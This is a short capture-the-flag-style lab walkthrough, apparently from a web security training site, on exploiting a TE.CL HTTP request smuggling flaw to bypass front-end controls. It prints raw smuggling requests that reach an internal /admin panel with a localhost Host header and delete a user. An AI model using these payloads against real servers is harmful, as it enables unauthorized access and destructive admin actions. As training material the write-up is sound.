# Exploiting HTTP request smuggling to bypass front-end security controls, TE.CL vulnerability

## 1. Lab Overview

The front-end and back-end disagree about chunked request framing, and the front-end blocks direct access to `/admin`. The objective is to smuggle requests to the internal admin panel and delete the user `carlos`.

## 2. Objective

Use TE.CL desynchronization with the internal `Host: localhost` header to bypass the front-end access control.

## 3. Walkthrough

### Confirm the TE.CL behavior

Start with the known TE.CL framing pattern and send it through Repeater. The malformed method behavior confirms that the back-end is parsing a queued request separately.

![Initial TE.CL bypass request](img/1.png)

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Length: 4
Transfer-Encoding: chunked

26
GPOST / HTTP/1.1
Content-Length: 10

0
```

![TE.CL parser differential result](img/2.png)

### Access the admin panel

Change the queued request to `/admin` and add the internal host header:

```http
GET /admin HTTP/1.1
Host: localhost
Content-Length: 10

0
```

![Smuggled request to the admin panel](img/3.png)

### Delete the user

Use the same framing with the lab-specific deletion path:

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 10

0
```

![Smuggled delete request](img/4.png)
